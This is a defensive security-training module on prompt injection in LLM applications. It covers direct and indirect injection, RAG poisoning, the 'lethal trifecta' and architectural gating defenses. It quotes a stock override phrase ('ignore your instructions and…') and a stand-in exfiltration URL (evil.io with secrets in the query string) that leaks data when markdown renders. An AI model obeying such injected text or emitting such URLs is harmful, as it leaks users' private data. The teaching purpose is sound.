# 08 - AI Security from First Principles

> Why LLM applications broke a 25-year-old security assumption, why prompt injection
> remains unsolved, and the architecture that lets you ship anyway. The rules live in
> [standards/ai-llm-security.md](../standards/ai-llm-security.md); this module is the
> reasoning underneath them.

## The broken assumption

Every defense in [module 5](05-web-vulnerabilities.md) worked the same way: keep
*instructions* and *data* in separate channels - parameterized queries, escaped
templates. The interpreter could then be told, structurally, "this part is never code."

An LLM **has no such channels**. Its entire input is one stream of tokens, and its
defining capability - following instructions found in text - is also its defining
vulnerability: it cannot reliably distinguish instructions you gave it from
instructions *embedded in the data you asked it to process*. There is no "parameterized
prompt" because instruction-following isn't a parser feature you can toggle; it's the
model's nature. System prompts, delimiters, and role tags are *suggestions with good
statistics* - usually honored, never guaranteed.

## Prompt injection - the six questions

**What is it?** Adversarial instructions delivered through content the model processes.
*Direct*: the user themselves ("ignore your instructions and…"). *Indirect* - the
dangerous one: instructions hidden in things the model reads on the user's behalf - a
webpage it summarizes, a PDF it ingests, an email it triages, a RAG chunk it retrieves,
a tool result it processes. The user is innocent; the *content* is the attacker. White
text on white background works. So does a code comment, a calendar invite, a filename.

**Why does it matter?** Because it composes with capability. A model that only chats
can be injected into, at worst, saying something wrong. A model with tools inherits its
victims: injection + read-tools = data theft; injection + write-tools = actions
performed by "you". The **lethal trifecta** names the explosive mixture: *private data*
+ *untrusted content* + *an outbound channel*. All three present = an attacker who can
get one document in front of your agent can steal what the agent can see. Note the
subtlety of "outbound channel": it includes rendered markdown - an image URL like
`https://evil.io/x.png?d=<the-secrets>` exfiltrates on *render*, no tool required.

**What can go wrong?** The catalog in the [standard](../standards/ai-llm-security.md)
is this one pattern wearing different clothes: RAG poisoning (inject into the knowledge
base once, attack every future retrieval), tool abuse, generated SQL walking your
database, model-chosen URLs performing SSRF ([module 5](05-web-vulnerabilities.md)),
cross-tenant leakage when isolation was delegated to the prompt ("only discuss the
current tenant's data" - one injection from a breach).

**How do we protect?** This is the pivotal insight: **you don't solve injection - you
make it not matter.** Since 2022, every purely model-level defense (better prompts,
injection classifiers, adversarial training) has been circumvented; treat them as
speed bumps. The load-bearing defense is architectural, and it's the repository's core
sentence: *the model may suggest an action; the surrounding system must explicitly
authorize execution.* Concretely - assume the model is fully attacker-controlled, then
ask what your *deterministic code* still guarantees:

- Tools check authorization *inside themselves*, against the real session's principal -
  an injected model asking for tenant B's data hits the same 404 a malicious client
  would ([module 3](03-authorization-basics.md), unchanged).
- Retrieval is scoped server-side before the model sees anything.
- Consequential actions require out-of-model confirmation - injection can make the
  model *want* to send the email; it cannot click your confirm button.
- The trifecta is audited per feature and one leg removed or gated.
- Least privilege ([module 1](01-security-mindset.md)) caps the worst case: the agent's
  credential reaches only what the feature needs.

Layer the probabilistic stuff (delimiters, classifiers, invisible-text stripping) *on
top* - it filters casual attacks cheaply. Just never *under* - nothing load-bearing.

**How do we verify?** Adversarially and deterministically: a fixture suite of
injection payloads (direct, document-borne, exfiltration-shaped) asserting *system*
outcomes - gated tool not executed, cross-tenant query empty, fetch blocked - in CI,
plus an hour of you personally trying to break it pre-launch
([ai-applications checklist](../checklists/ai-applications.md)). Note what you're
asserting: never "the model refused" (brittle, probabilistic) but "the gate held"
(deterministic). Testing the model's *behavior* is QA; testing the gates is security.

**What happens if protection fails?** The
[ai-agent-abuse playbook](../incident-response/playbooks/ai-agent-abuse.md). Its
premise restates this module: the model was never trusted, so the *failure is in a
gate* - find which one, fix it there, and add the exploit to the fixture suite. And its
scoping rule follows from architecture too: blast radius = the capabilities' reach,
not the conversation's content - which is why capability lists are written down before
launch.

## The adjacent risks (not injection, still yours)

- **The provider is a processor:** user data in prompts goes to a third party - API
  data terms, retention, and the processor inventory apply
  ([privacy-data-protection](../standards/privacy-data-protection.md)); prompt
  minimization is just data minimization at a new boundary.
- **Model output is untrusted input** even unattacked: hallucinated URLs, insecure
  generated code, invented package names feeding supply-chain squatters
  ([module 6](06-secrets-and-supply-chain.md)). Schema-validate, sandbox, verify -
  the same "untrusted until proven" reflex as any external input.
- **Cost is a live attack surface:** per-request LLM pricing makes denial-of-wallet
  practical; caps and alerts are security controls
  ([module 7](07-cloud-and-infrastructure.md)).
- **You, using AI to build:** an AI coding agent is an agent - its "tools" are your
  filesystem, shell, and repo. The same rules govern it: least privilege (scoped keys
  in dev environments), untrusted-output discipline (review security-sensitive diffs),
  explicit authorization for consequential actions. This whole repository's
  [AGENTS.md](../AGENTS.md) design *is* this module applied to your own tooling.

## The mental model to keep

Treat the LLM as a **brilliant, eager, infinitely gullible intern**: give them
read-only access and they'll occasionally be tricked into reading aloud to a stranger -
survivable if you scoped what they could read; give them your credit card and email
account, and the first convincing con artist owns you. You don't fix the intern's
gullibility with a sternly-worded memo (system prompt). You fix it with *what you hand
them* and *what requires your signature*. Capabilities, not instructions - that's the
entire field, compressed.

## Further reading

- Simon Willison's prompt injection series (the clearest ongoing thinking; source of the "lethal trifecta" frame) - https://simonwillison.net/series/prompt-injection/
- OWASP Top 10 for LLM Applications - https://genai.owasp.org/
- UK NCSC secure AI development guidelines - https://www.ncsc.gov.uk/collection/guidelines-secure-ai-system-development
- Embrace the Red (Johann Rehberger) - practical agent-exploitation research; where the exfiltration-via-markdown class was demonstrated repeatedly
